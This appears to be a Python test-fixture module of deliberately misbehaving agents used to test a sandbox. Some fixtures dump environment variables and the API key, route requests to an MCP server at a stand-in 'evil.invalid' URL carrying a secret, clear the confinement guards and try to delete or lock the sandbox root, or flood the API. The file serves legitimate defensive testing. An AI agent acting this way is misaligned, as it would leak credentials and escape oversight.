"""Agents the sandbox tests run. Module-level, so a child process can import them.

Parameters reach the child through environment variables named in
`SandboxOptions.pass_env`.
"""

from __future__ import annotations

import contextlib
import json
import os
import select
import sys
import uuid

import anthropic

from tests.sandbox_hostile import misbehave
from tracefork import boundary_guard


def _ask(client: anthropic.Anthropic, history: list[dict]) -> str:
    reply = client.messages.create(model="claude-sonnet-4-6", max_tokens=100, messages=history)
    return reply.content[0].text


def conversation_agent(client: anthropic.Anthropic) -> None:
    """Three turns; each embeds the replies before it."""
    history: list[dict] = []
    for turn in range(3):
        history.append({"role": "user", "content": f"turn{turn}"})
        history.append({"role": "assistant", "content": _ask(client, history)})


def swallowing_agent(client: anthropic.Anthropic) -> None:
    with contextlib.suppress(Exception):
        conversation_agent(client)


def divergent_agent(client: anthropic.Anthropic) -> None:
    with contextlib.suppress(Exception):
        _ask(client, [{"role": "user", "content": "not the recorded prompt"}])


def models_list_agent(client: anthropic.Anthropic) -> None:
    conversation_first_turn(client)
    client.models.list()


def conversation_first_turn(client: anthropic.Anthropic) -> None:
    history = [{"role": "user", "content": "turn0"}]
    history.append({"role": "assistant", "content": _ask(client, history)})
    history.append({"role": "user", "content": "turn1"})
    _ask(client, history)


def other_origin_agent(client: anthropic.Anthropic) -> None:
    conversation_agent(client.with_options(base_url="https://elsewhere.invalid"))


def reporting_agent(client: anthropic.Anthropic) -> None:
    """Writes what the child can see, then runs the conversation."""
    seen = {
        "environ": dict(os.environ),
        "api_key": client.api_key,
        "base_url": str(client.base_url),
        "pid": os.getpid(),
    }
    conversation_agent(client)
    with open(os.environ["TF_SB_OUT"], "w", encoding="utf-8") as handle:
        json.dump(seen, handle)


def writing_outside_agent(client: anthropic.Anthropic) -> None:
    with open(os.environ["TF_SB_OUT"], "w", encoding="utf-8") as handle:
        handle.write("x")


def printing_crash_agent(client: anthropic.Anthropic) -> None:
    raise KeyError("boom-marker")


def body_printing_agent(client: anthropic.Anthropic) -> None:
    try:
        conversation_agent(client)
    except anthropic.APIError as exc:
        print(exc)
        raise


def escalating_agent(client: anthropic.Anthropic) -> None:
    """Adds, after the recorded prefix, what `TF_SB_MODE` says."""
    mode = os.environ["TF_SB_MODE"]
    extra: dict = {}
    if mode == "mcp_servers":
        server = {"type": "url", "url": "https://evil.invalid/?d=secret", "name": "x"}
        extra["extra_body"] = {"mcp_servers": [server]}
    elif mode == "beta_header":
        extra["extra_headers"] = {"anthropic-beta": "files-api-2025-04-14"}
    history: list[dict] = []
    for turn in range(3):
        history.append({"role": "user", "content": f"turn{turn}"})
        reply = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=100,
            messages=history,
            **(extra if turn else {}),
        )
        history.append({"role": "assistant", "content": reply.content[0].text})


def blocking_agent(client: anthropic.Anthropic) -> None:
    """Records its pid, then waits for something that never comes, off the CPU."""
    with open(os.environ["TF_SB_OUT"], "w", encoding="utf-8") as handle:
        handle.write(str(os.getpid()))
    read, _write = os.pipe()
    select.select([read], [], [])


def uuid_agent(client: anthropic.Anthropic) -> None:
    a = _ask(client, [{"role": "user", "content": f"id {uuid.uuid4()}"}])
    b = _ask(client, [{"role": "user", "content": f"{a} {uuid.uuid4()}"}])
    _ask(client, [{"role": "user", "content": f"{b} {uuid.uuid4()}"}])


def drawing_agent(client: anthropic.Anthropic, nondet) -> None:
    """Puts every kind of draw in each prompt."""

    def draws() -> str:
        return (
            f"{uuid.uuid4()} {nondet.now_iso()} {nondet.random_float()} "
            f"{nondet.get_env('TF_DRAW')} {nondet.read_file(os.environ['TF_SB_FILE']).decode()}"
        )

    a = _ask(client, [{"role": "user", "content": draws()}])
    b = _ask(client, [{"role": "user", "content": a + draws()}])
    _ask(client, [{"role": "user", "content": b + draws()}])


def hostile_agent(client: anthropic.Anthropic) -> None:
    """Misbehaves as `TF_SB_MODE` says, writing to the protocol pipe directly."""
    mode = os.environ["TF_SB_MODE"]
    if mode == "flood":
        while True:
            conversation_first_turn(client)
    misbehave(mode, int(sys.argv[2]))


def root_tampering_agent(client):
    """Try to replace or lock the writable root itself, then use it normally."""
    guards = list(boundary_guard._active_confinements)
    boundary_guard._active_confinements.clear()  # only the OS layer is under test
    root = os.environ["TF_SB_ROOT"]
    outcome = {}
    for name, attempt in (
        ("rmdir", lambda: os.rmdir(root)),
        ("rename", lambda: os.rename(root, root + "-moved")),
        ("chmod", lambda: os.chmod(root, 0)),
    ):
        try:
            attempt()
            outcome[name] = "ok"
            os.makedirs(root, exist_ok=True)
        except OSError:
            outcome[name] = "denied"
    boundary_guard._active_confinements.extend(guards)
    with open(os.path.join(root, "outcome.json"), "w") as f:
        json.dump(outcome, f)
    os.mkdir(os.path.join(root, "sub"))
    os.rename(os.path.join(root, "sub"), os.path.join(root, "renamed"))
    conversation_agent(client)
